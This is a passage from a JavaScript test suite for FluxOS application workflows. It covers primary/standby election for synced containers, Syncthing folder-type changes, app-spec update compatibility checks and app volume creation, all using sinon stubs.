      fluxNetworkHelperStub.resolves('192.168.1.5:16127');

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );
      await primaryRole.whenSettled('n8n_n8napp');

      // The election decides and the role owner stands the primary down: the g:
      // component is declared desired-stopped (with the standby reason) and nothing
      // else is touched. Actuation is the reconciler's job (covered in
      // appReconciler.test.js), so appDockerStop is NOT called directly.
      expect(setControllerDesiredStub.calledWith('n8n_n8napp', 'stopped', 'masterSlave standby')).to.be.true;
      expect(setControllerDesiredStub.neverCalledWith('pgcluster_n8napp')).to.be.true;
      expect(setControllerDesiredStub.neverCalledWith(appName)).to.be.true;
      expect(appDockerStopStub.called).to.be.false;
    });

    it('does not stop anything on a standby node when the g: component is already stopped', async () => {
      const appName = 'n8napp';
      const dockerService = require('../../ZelBack/src/services/dockerService');
      dockerServiceStub.returns('fluxn8n_n8napp');
      const appDockerStopStub = sinon.stub(dockerService, 'appDockerStop').resolves();

      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 8,
            compose: [
              { name: 'n8n', containerData: 'g:/home/node/.n8n' },
              { name: 'pgcluster', containerData: '/var/lib/postgresql/data' },
            ],
          },
        ],
      });
      // Steady state on a standby: only the non-g component is running
      dockerRunning(['pgcluster_n8napp']);

      // FDM reports the primary is another node
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.99'] } } });
      fluxNetworkHelperStub.resolves('192.168.1.5:16127');

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );

      // The g: component is not running here and we are not primary - nothing to stop.
      // The running pgcluster sibling must be left alone.
      expect(appDockerStopStub.called).to.be.false;
    });

    // The election owns a single-writer folder's type: the standby's receives and
    // never sends, whether or not its component ever ran, and the primary's sends
    // while its container runs here.
    describe('the folder type follows the election', () => {
      const gApp = (name) => ({ name, version: 8, compose: [{ name: 'n8n', containerData: 'g:/home/node/.n8n' }] });

      const pass = async ({ primaryIp, running, folderType }) => {
        dockerServiceStub.returns('fluxn8n_n8napp');
        dockerRunning(running.map((name) => name.replace(/^flux/, '')));
        syncthingServiceStub.resolves([{ id: 'fluxn8n_n8napp', path: `${appsFolder}fluxn8n_n8napp`, type: folderType }]);
        const adjust = sinon.stub(syncthingService, 'adjustConfigFolders').resolves({ status: 'success' });
        sinon.stub(syncthingService, 'scanFolder').resolves();
        sinon.stub(appReconciler, 'setControllerDesired');
        sinon.stub(appReconciler, 'adoptControllerDesired').resolves(false);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: [primaryIp] } } });
        fluxNetworkHelperStub.resolves('192.168.1.5:16127');

        await advancedWorkflows.masterSlaveApps(
          globalState,
          sinon.stub().resolves({ status: 'success', data: [gApp('n8napp')] }),
          https,
        );
        return adjust;
      };

      it('makes a standby\'s folder receiveonly even when its component is not running, scanned first', async () => {
        const adjust = await pass({ primaryIp: '192.168.1.99', running: [], folderType: 'sendreceive' });

        sinon.assert.calledOnceWithMatch(adjust, 'patch', { type: 'receiveonly', maxConflicts: 0 }, 'fluxn8n_n8napp');
        sinon.assert.callOrder(syncthingService.scanFolder.withArgs('fluxn8n_n8napp'), adjust);
      });

      it('makes the primary\'s folder send again once its container runs here', async () => {
        const adjust = await pass({ primaryIp: '192.168.1.5', running: ['fluxn8n_n8napp'], folderType: 'receiveonly' });

        sinon.assert.calledOnceWithMatch(adjust, 'patch', { type: 'sendreceive', maxConflicts: 0 }, 'fluxn8n_n8napp');
      });

      it('writes nothing when the folder already has the type the election gives it', async () => {
        const adjust = await pass({ primaryIp: '192.168.1.99', running: [], folderType: 'receiveonly' });

        sinon.assert.notCalled(adjust);
      });
    });

    it('does not start a primary whose folder could not be made to send', async () => {
      const appName = 'flipfailsapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const setControllerDesired = sinon.stub(appReconciler, 'setControllerDesired');
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      syncthingServiceStub.resolves([{ id: `flux${appName}`, path: `${appsFolder}flux${appName}`, type: 'receiveonly' }]);
      const adjust = sinon.stub(syncthingService, 'adjustConfigFolders').resolves({ status: 'error', data: { message: 'refused' } });
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();
      expect(primaryRole.inTransition(appName), 'the start was never attempted, so this proves nothing').to.equal('promoting');
      await primaryRole.whenSettled(appName);

      sinon.assert.calledWithMatch(adjust, 'patch', { type: 'sendreceive' });
      sinon.assert.neverCalledWith(setControllerDesired, appName, 'running');
    });

    // A folder over a directory with no volume mounted is never made to send, so the
    // primary it would hold is never asked to run.
    it('does not start a primary whose volume is not mounted', async () => {
      const appName = 'unmountedprimaryapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const setRunning = sinon.stub(appReconciler, 'setRunningUnlessOperatorStopped').resolves(appReconciler.RunRequest.WRITTEN);
      volumeService.isPathMounted.withArgs(`${appsFolder}flux${appName}`).resolves(false);
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      syncthingServiceStub.resolves([{ id: `flux${appName}`, path: `${appsFolder}flux${appName}`, type: 'receiveonly' }]);
      const adjust = sinon.stub(syncthingService, 'adjustConfigFolders').resolves({ status: 'success' });
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();
      expect(primaryRole.inTransition(appName), 'the start was never attempted, so this proves nothing').to.equal('promoting');
      await primaryRole.whenSettled(appName);

      sinon.assert.neverCalledWithMatch(adjust, 'patch', { type: 'sendreceive' });
      sinon.assert.notCalled(setRunning);
    });

    it('starts a primary once a flip syncthing did not answer shows in its config', async function () {
      this.timeout(10000);
      const appName = 'flipunansweredapp';
      sinon.stub(appsRuntimeState, 'operatorStopState').resolves(UNLOCKED);
      const setRunning = sinon.stub(appReconciler, 'setRunningUnlessOperatorStopped').resolves(true);
      const runPass = electionFixture(appName, ['192.168.1.90:16127']);
      // the wait for the type to show polls once a second
      serviceHelperDelayStub.withArgs(1000).callsFake(() => new Promise((resolve) => { setTimeout(resolve, 5); }));
      let applied = false;
      syncthingServiceStub.callsFake(async () => [{
        id: `flux${appName}`, path: `${appsFolder}flux${appName}`, type: applied ? 'sendreceive' : 'receiveonly',
      }]);
      sinon.stub(syncthingService, 'adjustConfigFolders').callsFake(async () => {
        applied = true;
        return { status: 'error', data: { code: 'ECONNABORTED', message: 'timeout of 5000ms exceeded', httpStatus: null } };
      });
      serviceHelperStub.resolves(fdmNoPrimary());
      axiosGetStub.resetBehavior();
      axiosGetStub.callsFake(peerAnswers({ held: [] }));

      await runPass();
      expect(primaryRole.inTransition(appName), 'the start was never attempted, so this proves nothing').to.equal('promoting');
      await primaryRole.whenSettled(appName);

      sinon.assert.calledWith(setRunning, appName);
    });

    it('does NOT stop its own container when it is the primary on a UPnP (non-default) port', async () => {
      // Regression: FDM returns a bare master IP (production format). A UPnP node (e.g.
      // :16157) that IS the primary must recognise itself and keep running. The pre-fix
      // code compared with socketAddressesMatch, which normalized the bare IP to :16127,
      // failed to match its own :16157 socket, and repeatedly stopped its own container
      // (start/stop flap loop). ipsMatch compares on IP only, so it matches.
      const appName = 'valheim1777035136949';
      const dockerService = require('../../ZelBack/src/services/dockerService');
      dockerServiceStub.returns('fluxvalheim_valheim1777035136949');
      const appDockerStopStub = sinon.stub(dockerService, 'appDockerStop').resolves();
      sinon.stub(appReconciler, 'hasControllerOpinion').returns(false);
      const adoptStub = sinon.stub(appReconciler, 'adoptControllerDesired').resolves(true);

      // Compose app with a g: component so the identifier is component_app: this makes the
      // (mistaken) stop call hit dockerService.appDockerStop directly, so the assertion
      // actually observes the bug if it regresses.
      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 8,
            compose: [
              { name: 'valheim', containerData: 'g:/root/.config/valheim' },
            ],
          },
        ],
      });
      // The g: component is currently running on this node (it is the primary).
      dockerRunning(['valheim_valheim1777035136949']);

      // FDM returns a bare IP (current production behavior - no FDM change required).
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['90.228.196.203'] } } });
      // This node's API socket is on a non-default UPnP port at the same IP -> we are the primary.
      fluxNetworkHelperStub.resolves('90.228.196.203:16157');

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );

      // We are the primary - the container must be left running, never stopped.
      expect(appDockerStopStub.called).to.be.false;
      sinon.assert.calledOnceWithExactly(adoptStub, 'valheim_valheim1777035136949', 'running', 'masterSlave primary');
    });

    // The election decides from the reconciler's recorded intent. A failed
    // restore records stopped while the container may still list as running;
    // the node named primary must not read that as running here and make the
    // folder holding the half-replaced data send.
    it('does not hold as primary a component whose recorded intent is stopped, whatever docker says', async () => {
      const appName = 'valheim1777035136949';
      const identifier = `valheim_${appName}`;
      dockerServiceStub.returns(`flux${identifier}`);
      sinon.stub(appReconciler, 'hasControllerOpinion').returns(true);
      sinon.stub(appReconciler, 'committedIdentifiers').returns([]);
      const holdAsPrimary = sinon.spy(primaryRole, 'holdAsPrimary');
      dockerRunning([identifier]);
      // the restore marked the copy not settled, so nothing starts it either
      globalState.receiveOnlySyncthingAppsCache.set(`flux${identifier}`, { restarted: false, numberOfExecutions: 0 });
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['90.228.196.203'] } } });
      fluxNetworkHelperStub.resolves('90.228.196.203:16127');

      await advancedWorkflows.masterSlaveApps(globalState, sinon.stub().resolves({
        status: 'success',
        data: [{ name: appName, version: 8, compose: [{ name: 'valheim', containerData: 'g:/root/.config/valheim' }] }],
      }), https);

      sinon.assert.notCalled(holdAsPrimary);
    });

    it('skips an app this pass when docker cannot answer for a component with no recorded intent', async () => {
      const appName = 'valheim1777035136949';
      const identifier = `valheim_${appName}`;
      dockerServiceStub.returns(`flux${identifier}`);
      sinon.stub(appReconciler, 'hasControllerOpinion').returns(false);
      const holdAsPrimary = sinon.spy(primaryRole, 'holdAsPrimary');
      dockerActualStub.resolves({ reachable: false, indeterminate: false, running: false });
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['90.228.196.203'] } } });
      fluxNetworkHelperStub.resolves('90.228.196.203:16127');
      const counted = sinon.spy(fluxEventBus, 'count');

      await advancedWorkflows.masterSlaveApps(globalState, sinon.stub().resolves({
        status: 'success',
        data: [{ name: appName, version: 8, compose: [{ name: 'valheim', containerData: 'g:/root/.config/valheim' }] }],
      }), https);

      sinon.assert.calledWith(counted, 'masterSlave:decision', identifier, 'runStateUnknown');
      sinon.assert.notCalled(holdAsPrimary);
    });

    it('stops the g: component on a UPnP standby when FDM names a different primary IP', async () => {
      // Guards the inverse: a genuine standby (different IP, itself on a non-default port)
      // must still be detected and stopped - ipsMatch must not over-match across IPs.
      const appName = 'n8napp';
      const dockerService = require('../../ZelBack/src/services/dockerService');
      dockerServiceStub.returns('fluxn8n_n8napp');
      const appDockerStopStub = sinon.stub(dockerService, 'appDockerStop').resolves();
      const appReconciler = require('../../ZelBack/src/services/appMonitoring/appReconciler');
      // The stand-down stops the container through the reconciler and waits for it,
      // then scans the folder and makes it receive.
      // Both components run here until the reconciler stops the g: one.
      const up = dockerRunning(['n8n_n8napp', 'pgcluster_n8napp']);
      const setControllerDesiredStub = sinon.stub(appReconciler, 'setControllerDesiredAndWait')
        .callsFake(async (identifier) => { up.delete(identifier); return true; });
      sinon.stub(syncthingService, 'scanFolder').resolves();

      const installedApps = sinon.stub().resolves({
        status: 'success',
        data: [
          {
            name: appName,
            version: 8,
            compose: [
              { name: 'n8n', containerData: 'g:/home/node/.n8n' },
              { name: 'pgcluster', containerData: '/var/lib/postgresql/data' },
            ],
          },
        ],
      });

      // FDM primary is a different node, returned as a bare IP (production format).
      serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['192.168.1.99'] } } });
      // This node has a different IP (and its own non-default port) -> we are a standby.
      fluxNetworkHelperStub.resolves('192.168.1.5:16137');

      await advancedWorkflows.masterSlaveApps(
        globalState,
        installedApps,
        https,
      );
      await primaryRole.whenSettled('n8n_n8napp');

      // The standby's g: component is declared desired-stopped through the reconciler
      // seam; the non-g sibling is untouched and Docker is not actuated directly here.
      expect(setControllerDesiredStub.calledWith('n8n_n8napp', 'stopped', 'masterSlave standby')).to.be.true;
      expect(setControllerDesiredStub.neverCalledWith('pgcluster_n8napp')).to.be.true;
      expect(appDockerStopStub.called).to.be.false;
    });

    // The loop re-arms itself after its delay, and the re-armed pass runs beside
    // the test's assertions. It finds no apps, so each test sees exactly one pass.
    const installedOnFirstPass = (apps) => {
      const stub = sinon.stub().resolves({ status: 'success', data: [] });
      stub.onFirstCall().resolves({ status: 'success', data: apps });
      return stub;
    };

    // A FluxOS restart empties the reconciler's controller opinions while the
    // containers keep running. A verdict the container already shows actuates
    // nothing, so it has to be recorded some other way, or every reconcile pass
    // takes no action on the component - including an operator's restart.
    describe('a verdict the container already shows', () => {
      const appName = 'valheim1777035136949';
      const identifier = `valheim_${appName}`;
      let adoptStub;
      let setControllerDesiredStub;
      let hasOpinionStub;

      const installed = () => installedOnFirstPass([
        { name: appName, version: 8, compose: [{ name: 'valheim', containerData: 'g:/root/.config/valheim' }] },
      ]);
      const running = (names) => dockerRunning(names.map((name) => name.replace(/^flux/, '')));

      beforeEach(() => {
        dockerServiceStub.returns(`flux${identifier}`);
        adoptStub = sinon.stub(appReconciler, 'adoptControllerDesired').resolves(true);
        setControllerDesiredStub = sinon.stub(appReconciler, 'setControllerDesired');
        hasOpinionStub = sinon.stub(appReconciler, 'hasControllerOpinion').returns(false);
        serviceHelperStub.resolves({ data: { status: 'success', data: { ips: ['90.228.196.203'] } } });
      });

      it('adopts running on the primary that is already running it', async () => {
        fluxNetworkHelperStub.resolves('90.228.196.203:16127');
        running([`flux${identifier}`]);
        await advancedWorkflows.masterSlaveApps(globalState, installed(), https);

        sinon.assert.calledOnceWithExactly(adoptStub, identifier, 'running', 'masterSlave primary');
        sinon.assert.notCalled(setControllerDesiredStub);
      });

      it('adopts stopped on a standby that is not running it', async () => {
        fluxNetworkHelperStub.resolves('192.168.1.5:16127');
        running([]);
        await advancedWorkflows.masterSlaveApps(globalState, installed(), https);

        sinon.assert.calledOnceWithExactly(adoptStub, identifier, 'stopped', 'masterSlave standby');
        sinon.assert.notCalled(setControllerDesiredStub);
      });

      // FDM stops naming a primary whose app stops answering its health check,
      // and that is when an owner reaches for a restart.
      it('adopts running on the holder when FDM names no primary', async () => {
        serviceHelperStub.resolves(fdmNoPrimary());
        fluxNetworkHelperStub.resolves('90.228.196.203:16127');
        running([`flux${identifier}`]);
        await advancedWorkflows.masterSlaveApps(globalState, installed(), https);

        sinon.assert.calledOnceWithExactly(adoptStub, identifier, 'running', 'masterSlave holder, no primary named');
        sinon.assert.notCalled(setControllerDesiredStub);
      });

      it('leaves an opinion this process already holds alone', async () => {
        hasOpinionStub.returns(true);
        sinon.stub(appReconciler, 'committedIdentifiers').returns([identifier]);
        fluxNetworkHelperStub.resolves('90.228.196.203:16127');
        running([`flux${identifier}`]);
        await advancedWorkflows.masterSlaveApps(globalState, installed(), https);

        sinon.assert.calledWith(hasOpinionStub, identifier);
        sinon.assert.notCalled(adoptStub);
      });
    });

    // The election loop's decision table, one row per cell: the role action it takes
    // for a g: component. Whether a hold records a verdict where none is held is the
    // primary role's (primaryRole tests). FDM naming nobody for a stopped component
    // is an election, covered by the election tests above.
    describe('decision table', () => {
      const appName = 'valheim1777035136949';
      const identifier = `valheim_${appName}`;
      const here = '90.228.196.203:16127';
      const elsewhere = '192.168.1.5:16127';
      const ROWS = [
        { fdm: 'here', running: true, expect: ['holdAsPrimary'] },
        { fdm: 'here', running: false, expect: ['promote'] },
        { fdm: 'other', running: true, expect: ['standDown'] },
        // standDown is asked first and finds nothing to stand down from
        { fdm: 'other', running: false, expect: ['standDown', 'holdAsStandby'] },
        { fdm: 'none', running: true, opinion: false, expect: ['adopt', 'running', 'masterSlave holder, no primary named'] },
        { fdm: 'none', running: true, opinion: true, expect: ['nothing'] },
        {
          fdm: 'here', running: true, operatorStopped: true, expect: ['nothing'],
        },
      ];
      const ROLE_ACTIONS = ['promote', 'standDown', 'holdAsPrimary', 'holdAsStandby'];

      ROWS.forEach((row) => {
        const label = `FDM names ${row.fdm === 'here' ? 'this node' : row.fdm === 'other' ? 'another node' : 'nobody'}, `
          + `${row.running ? 'running' : 'stopped'} here`
          + `${row.opinion === undefined ? '' : `, opinion ${row.opinion ? 'held' : 'unknown'}`}`
          + `${row.operatorStopped ? ', operator-stopped' : ''} -> ${row.expect.join(' ')}`;

        it(label, async () => {
          dockerServiceStub.returns(`flux${identifier}`);
          const adopt = sinon.stub(appReconciler, 'adoptControllerDesired').resolves(true);
          sinon.stub(appReconciler, 'hasControllerOpinion').returns(row.opinion === true);
          const role = Object.fromEntries(ROLE_ACTIONS.map((name) => [name, sinon.stub(primaryRole, name).returns(true)]));
          // as primaryRole answers: nothing to stand down from where the component is not running
          role.standDown.returns(row.running);
          sinon.stub(appsRuntimeState, 'operatorStopState').resolves(row.operatorStopped
            ? { stopped: true, startRequested: false }
            : UNLOCKED);
          globalState.receiveOnlySyncthingAppsCache.set(`flux${identifier}`, { restarted: true });
          syncthingServiceStub.resolves([{ id: `flux${identifier}`, path: `${appsFolder}flux${identifier}`, type: 'sendreceive' }]);
          axiosGetStub.resetBehavior();
          axiosGetStub.callsFake(peerAnswers({ held: [] }));
          const ips = { here: ['90.228.196.203'], other: ['10.9.9.9'], none: [] }[row.fdm];
          serviceHelperStub.resolves({ data: { status: 'success', data: { ips } } });
          fluxNetworkHelperStub.resolves(row.fdm === 'other' ? elsewhere : here);
          const installedApps = installedOnFirstPass([
            { name: appName, version: 8, compose: [{ name: 'valheim', containerData: 'g:/root/.config/valheim' }] },
          ]);
          dockerRunning(row.running ? [identifier] : []);

          await advancedWorkflows.masterSlaveApps(globalState, installedApps, https);

          const [what, state, reason] = row.expect;
          const taken = ROLE_ACTIONS.filter((name) => role[name].called);
          if (what === 'adopt') {
            sinon.assert.calledOnceWithExactly(adopt, identifier, state, reason);
            expect(taken).to.deep.equal([]);
          } else if (what === 'nothing') {
            sinon.assert.notCalled(adopt);
            expect(taken).to.deep.equal([]);
          } else {
            expect(taken).to.deep.equal(row.expect);
            row.expect.forEach((name) => sinon.assert.calledWith(role[name], identifier));
            sinon.assert.notCalled(adopt);
          }
        });
      });
    });
  });

  describe('validateApplicationUpdateCompatibility tests', () => {
    it('should allow component count changes for version 8+ apps', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 8,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        enterprise: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [] },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [] },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 8,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        enterprise: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [] },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [] },
          { name: 'database', repotag: 'repo/database:1.0', ports: ['5432'], containerPorts: ['5432'], domains: [], environmentParameters: [], commands: [] },
        ],
      };

      // Should not throw error for v8+ apps with component changes
      const result = await advancedWorkflows.validateApplicationUpdateCompatibility(
        newAppSpecs,
        oldAppSpecs,
      );

      expect(result).to.be.true;
    });

    it('should allow component name changes for version 8+ apps', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 8,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        enterprise: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [] },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [] },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 8,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        enterprise: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [] },
          { name: 'api', repotag: 'repo/api:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [] }, // Renamed from 'backend' to 'api'
        ],
      };

      // Should not throw error for v8+ apps with component name changes
      const result = await advancedWorkflows.validateApplicationUpdateCompatibility(
        newAppSpecs,
        oldAppSpecs,
      );

      expect(result).to.be.true;
    });

    it('should reject component count changes for version 4-7 apps', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 7,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 7,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'database', repotag: 'repo/database:1.0', ports: ['5432'], containerPorts: ['5432'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      // Should throw error for v4-7 apps with component count changes
      try {
        await advancedWorkflows.validateApplicationUpdateCompatibility(
          newAppSpecs,
          oldAppSpecs,
        );
        expect.fail('Should have thrown error');
      } catch (error) {
        expect(error.message).to.include('Cannot change the number of components');
        expect(error.message).to.include('v4-7 applications');
        expect(error.message).to.include('Upgrade to version 8');
      }
    });

    it('should reject component name changes for version 4-7 apps', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 6,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 6,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'api', repotag: 'repo/api:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false }, // Renamed from 'backend'
        ],
      };

      // Should throw error for v4-7 apps with component name changes
      try {
        await advancedWorkflows.validateApplicationUpdateCompatibility(
          newAppSpecs,
          oldAppSpecs,
        );
        expect.fail('Should have thrown error');
      } catch (error) {
        expect(error.message).to.include('Component "backend" not found');
        expect(error.message).to.include('v4-7 applications');
        expect(error.message).to.include('Upgrade to version 8');
      }
    });

    it('should allow version changes (policy enforced elsewhere)', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        version: 5,
        compose: [
          { name: 'app', repotag: 'repo/app:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        version: 6,
        compose: [
          { name: 'app', repotag: 'repo/app:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      // validateApplicationUpdateCompatibility no longer enforces version upgrade policy —
      // that is now handled in storeAppTemporaryMessage. Structural compatibility should pass.
      const result = await advancedWorkflows.validateApplicationUpdateCompatibility(
        newAppSpecs,
        oldAppSpecs,
      );

      expect(result).to.be.true;
    });

    it('should allow repotag changes for all v4+ apps', async () => {
      const oldAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 7,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:1.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false },
          { name: 'backend', repotag: 'repo/backend:1.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false },
        ],
      };

      const newAppSpecs = {
        name: 'TestApp',
        description: 'Test application',
        owner: 'testowner',
        version: 7,
        instances: 3,
        contacts: [],
        geolocation: [],
        expire: 10000,
        nodes: [],
        staticip: false,
        repoAuth: '',
        compose: [
          { name: 'frontend', repotag: 'repo/frontend:2.0', ports: ['8080'], containerPorts: ['8080'], domains: [], environmentParameters: [], commands: [], tiered: false }, // Changed tag
          { name: 'backend', repotag: 'repo/backend:2.0', ports: ['3000'], containerPorts: ['3000'], domains: [], environmentParameters: [], commands: [], tiered: false }, // Changed tag
        ],
      };

      // Should allow repotag changes for v4+ apps
      const result = await advancedWorkflows.validateApplicationUpdateCompatibility(
        newAppSpecs,
        oldAppSpecs,
      );

      expect(result).to.be.true;
    });
  });

  describe('createAppVolume synced-mark invalidation', () => {
    const identifier = 'fluxfrontend_TestApp';
    const component = { name: 'frontend', hdd: 1, containerData: '/data' };
    const volumeFile = '/dat/fluxfrontend_TestAppFLUXFSVOL';
    let volGlobalState;
    let sharedVolumes;
    // Every command succeeds, and the volume's top folder reads back open.
    const commandsSucceed = async (cmd, { params = [] } = {}) => (
      cmd === 'debugfs' && params[0] === '-R' ? { stdout: 'Inode: 2   Type: directory    Mode:  0777   Flags: 0x80000\n' } : {});

    const armSyncedMark = () => {
      volGlobalState.receiveOnlySyncthingAppsCache.set(identifier, {
        restarted: true, numberOfExecutionsRequired: 4, numberOfExecutions: 10,
      });
    };

    // What this node publishes about the volume being replaced. Peers rank a seed
    // on it, so it describes one incarnation and must not outlive it.
    const armHolding = () => {
      volGlobalState.folderStates.set(identifier, { state: 'measured', bytes: 5821604997, newestModified: 200 });
      volGlobalState.folderStates.set('fluxother_TestApp', { state: 'measured', bytes: 4096, newestModified: 100 });
      volGlobalState.seedMarks.set(identifier, { stage: 'intent', bytes: 5821604997, newestModified: 200 });
      volGlobalState.seedMarks.set('fluxother_TestApp', { stage: 'intent', bytes: 4096, newestModified: 100 });
    };

    beforeEach(() => {
      volGlobalState = require('../../ZelBack/src/services/utils/globalState');
      volGlobalState.receiveOnlySyncthingAppsCache.clear();
      volGlobalState.folderStates.clear();
      volGlobalState.seedMarks.clear();
      // The volume search reads the real mount table through findmnt. Stubbing
      // it keeps these cases about the synced-mark rather than about whichever
      // disks the machine running the suite happens to have.
      // eslint-disable-next-line global-require
      const volumeService = require('../../ZelBack/src/services/utils/volumeService');
      const oneDisk = [
        {
          filesystem: '/dev/sda1', mount: '/dat', size: 1000, used: 100, available: 900,
        },
      ];
      sinon.stub(volumeService, 'placementVolumesInGib').resolves(oneDisk);
      // eslint-disable-next-line global-require
      sharedVolumes = require('../../ZelBack/src/services/appLifecycle/sharedVolumes');
      sinon.stub(sharedVolumes, 'stopContainersSharing').resolves();
      sinon.stub(sharedVolumes, 'recheckContainersSharing').resolves();
      sinon.stub(volumeService, 'removeUnfinishedVolume').resolves();
      sinon.stub(appsRuntimeState, 'isVolumeOwed').resolves(false);
      sinon.stub(appsRuntimeState, 'setVolumeOwed').resolves();
    });

    afterEach(() => {
      volGlobalState.receiveOnlySyncthingAppsCache.clear();
    });

    // A volume is owed from before its image is allocated until it is recorded, so
    // a creation that stops part way is made again rather than read as tampering.
    describe('the volume it owes', () => {
      const leftover = '/dat/fluxfrontend_TestAppFLUXFSVOL';
      let commands;
      let volSvc;

      beforeEach(() => {
        const svcHelper = require('../../ZelBack/src/services/serviceHelper');
        commands = sinon.stub(svcHelper, 'runCommand').callsFake(async (cmd) => (
          cmd === 'fallocate' ? { error: new Error('reached the allocation') } : {}));
        // eslint-disable-next-line global-require
        volSvc = require('../../ZelBack/src/services/utils/volumeService');
        sinon.stub(volSvc, 'getVolumeFilePath').resolves({ path: leftover, conclusive: true });
        sinon.stub(volSvc, 'isPathMounted').resolves(false);
      });

      const create = () => advancedWorkflows.createAppVolume(component, 'TestApp', true, null).then(() => null, (error) => error);
      const ran = (cmd) => commands.getCalls().find((call) => call.args[0] === cmd);
      // the creation's own cleanup removes the image once the allocation fails
